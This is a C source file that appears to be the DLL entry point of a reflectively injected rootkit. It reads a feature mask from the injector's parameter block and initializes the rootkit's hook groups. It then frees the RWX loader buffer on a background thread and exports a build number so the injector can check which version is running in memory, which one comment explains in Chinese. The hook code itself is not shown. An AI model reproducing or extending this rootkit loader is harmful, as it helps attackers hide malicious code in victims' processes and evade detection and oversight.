#include "ctmindef.h"
#include "Rootkit.h"
#include "ReflectiveDllMain.h"
#include "ctbuild.h"

// 载荷自身携带构建号：注入器从 DLL 文件里读这个导出值，和目标 header 里的构建号对比，
// 就能判断内存里跑的是不是当前构建（不依赖控制台和载荷是否同时重编）。
__declspec(dllexport) const DWORD CtPayloadBuild = CT_BUILD_NUMBER;

static DWORD WINAPI FreeReflectiveLoader(LPVOID parameter)
{
	Sleep(100);
	VirtualFree(parameter, 0, MEM_RELEASE);
}

BOOL WINAPI DllMain(_In_ HINSTANCE module, _In_ DWORD reason, _In_ LPVOID reserved)
{
	if (reason == DLL_PROCESS_ATTACH)
	{
		// "reserved" is the CT_LOAD_PARAMS block written by the injector, so the DLL can be told
		// which hook groups to install. It also owns the DLL buffer, which is freed below.
		PCT_LOAD_PARAMS parameters = (PCT_LOAD_PARAMS)reserved;
		DWORD featureMask = parameters ? parameters->FeatureMask : 0;

		if (!InitializeRootkit(featureMask))
		{
			// If the rootkit could not initialize, is already injected, or not eligible for this process, detach the DLL.
			return FALSE;
		}

		// After ReflectiveMain returned, this buffer should be freed, because it is an RWX buffer
		// that is no longer needed. The parameter block lives in the same allocation.
		if (parameters)
		{
			CreateThread(NULL, 0, FreeReflectiveLoader, parameters->DllBase, 0, NULL);
		}
	}
	else if (reason == DLL_PROCESS_DETACH)
	{
		UninitializeRootkit();
	}

	return TRUE;
}
